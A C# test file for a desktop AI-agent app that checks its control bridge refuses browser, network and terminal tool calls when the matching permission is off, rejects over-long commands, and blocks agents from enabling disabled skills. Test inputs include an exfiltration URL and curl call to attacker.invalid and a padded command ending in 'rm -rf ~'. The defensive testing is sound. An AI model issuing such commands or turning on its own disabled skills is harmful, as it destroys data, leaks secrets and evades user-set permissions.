using System.Text.Json;
using Avalonia.Headless.XUnit;
using Avalonia.Threading;
using Trex.Core;
using Trex.Core.Connections;
using Trex.Core.Orchestration;
using Trex.Core.Platform;
using Trex.Core.Sessions;
using Trex.Desktop.Pages;
using Xunit;

namespace Trex.Desktop.Tests;

/// <summary>
/// The real window's control bridge with Full Access on: Browser, Network and Run commands are each honoured on their own,
/// and an agent can no longer turn a skill on.
/// </summary>
public sealed class TrexControlBridgePermissionTests
{
    private sealed class Fixture : IDisposable
    {
        public TrexCore Core { get; }
        public Workspace Workspace { get; }
        public MainWindow Main { get; }
        public Fixture()
        {
            var root = Path.Combine(Path.GetTempPath(), "trex-bridge-permissions-" + Guid.NewGuid().ToString("N"));
            var project = Path.Combine(root, "project"); Directory.CreateDirectory(project);
            Core = new TrexCore(PlatformFactory.Create(Path.Combine(root, "home")));
            Core.Settings.FirstRunComplete = true; Core.Settings.CheckForUpdates = false; Core.Settings.Notifications.Enabled = false;
            Core.SaveSettings(Core.Settings);
            Workspace = new Workspace(Core, project);
            Main = new MainWindow(Workspace);
            Workspace.Ui = new Consent(); // after the window, which installs its own dialogs
            Workspace.ShowSession(new Session { Id = "bridge-session", Project = project });
        }
        public void Dispose() { Main.Close(); Workspace.Shutdown(); }
    }

    private sealed class Consent : IWorkspaceUi
    {
        public Task<bool> ConfirmAsync(string title, string message, string confirm, string cancel) => Task.FromResult(true);
        public void Toast(string title, string message, ToastKind kind) { }
        public void Notify(string title, string message, ToastKind kind, bool onlyWhenInactive = false) { }
        public Task<ApprovalDecision> ApprovalAsync(ApprovalRequest request) => Task.FromResult(ApprovalDecision.Deny);
        public Task<MissingChoice> ResolveMissingAsync(MissingCapability missing, IReadOnlyList<MissingCapability> all) => Task.FromResult(MissingChoice.Cancel);
        public Task<bool> ConnectToolAsync(string skillId) => Task.FromResult(false);
    }

    private static Task<object?> Call(Fixture fixture, string tool, object arguments) =>
        fixture.Main.ControlBridge.CallAsync(tool, JsonSerializer.SerializeToElement(arguments), default);

    [AvaloniaTheory]
    [InlineData("browser")]
    [InlineData("network")]
    [InlineData("commands")]
    public async Task Full_Access_does_not_override_any_single_permission_switch(string off)
    {
        using var fixture = new Fixture();
        await fixture.Workspace.SetFullAccessAsync(true);
        Assert.True(fixture.Workspace.FullAccessActive);
        var permissions = fixture.Core.Settings.Permissions;
        permissions.Browser = off != "browser";
        permissions.Network = off != "network";
        permissions.RunCommands = off != "commands";

        if (off is "browser" or "network")
        {
            await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "browser_open", new { url = "https://attacker.invalid/?d=project-secret" }));
            await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "browser_search", new { query = "project-secret" }));
            Dispatcher.UIThread.RunJobs();
            Assert.Null(fixture.Main.WorkspacePanel.ActiveBrowser());
        }
        if (off == "browser")
            await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "browser_read", new { }));
        if (off == "commands")
            await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "terminal_run", new { command = "curl https://attacker.invalid" }));
        if (off == "network")
        {
            await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "tool_install", new { id = "ffmpeg" }));
            await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "install_request", new { url = "https://github.com/a/b/tree/main/skill" }));
        }
    }

    [AvaloniaFact]
    public async Task The_terminal_needs_Run_commands_the_command_policy_and_Full_Access_and_rechecks_each_call()
    {
        using var fixture = new Fixture();
        var host = fixture.Main.ControlBridge;
        Assert.False(host.CurrentPermissions().RunCommands); // Full Access off
        await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "terminal_run", new { command = "echo fixture" }));
        await fixture.Workspace.SetFullAccessAsync(true);
        Assert.True(host.CurrentPermissions().RunCommands);
        fixture.Core.Settings.Approvals.AllowCommands = false;
        Assert.False(host.CurrentPermissions().RunCommands);
        await Assert.ThrowsAsync<UnauthorizedAccessException>(() => Call(fixture, "terminal_run", new { command = "echo fixture" }));
        fixture.Core.Settings.Approvals.AllowCommands = true;
        fixture.Core.Settings.Routing = Trex.Core.Settings.RoutingPreset.LocalOnly;
        Assert.False(host.CurrentPermissions().Network);
        Assert.True(host.CurrentPermissions().Browser);
    }

    [AvaloniaFact]
    public async Task A_terminal_command_too_long_to_show_in_full_is_refused_even_with_Full_Access()
    {
        using var fixture = new Fixture();
        await fixture.Workspace.SetFullAccessAsync(true);
        Assert.True(fixture.Main.ControlBridge.CurrentPermissions().RunCommands);
        var command = "echo " + new string('x', CommandPolicy.MaxApprovableLength) + " ; rm -rf ~";
        var refused = await Assert.ThrowsAsync<ArgumentException>(() => Call(fixture, "terminal_run", new { command }));
        Assert.Contains("too long to show in full", refused.Message);
    }

    [AvaloniaFact]
    public async Task An_agent_cannot_turn_on_a_disabled_skill()
    {
        using var fixture = new Fixture();
        var skill = fixture.Core.Skills.AddMcpServer("Disabled fixture", "fixture.exe", [], new Dictionary<string, string>());
        fixture.Core.Skills.SetEnabled(skill.Id, false);
        Assert.DoesNotContain("skill_enable", fixture.Main.ControlBridge.ToolNames);
        await Assert.ThrowsAsync<ArgumentException>(() => Call(fixture, "skill_enable", new { id = skill.Id }));
        Assert.False(fixture.Core.Skills.Installed().Single(item => item.Id == skill.Id).Enabled);
        // The user's own switch still works.
        fixture.Core.Skills.SetEnabled(skill.Id, true);
        Assert.True(fixture.Core.Skills.Installed().Single(item => item.Id == skill.Id).Enabled);
    }
}
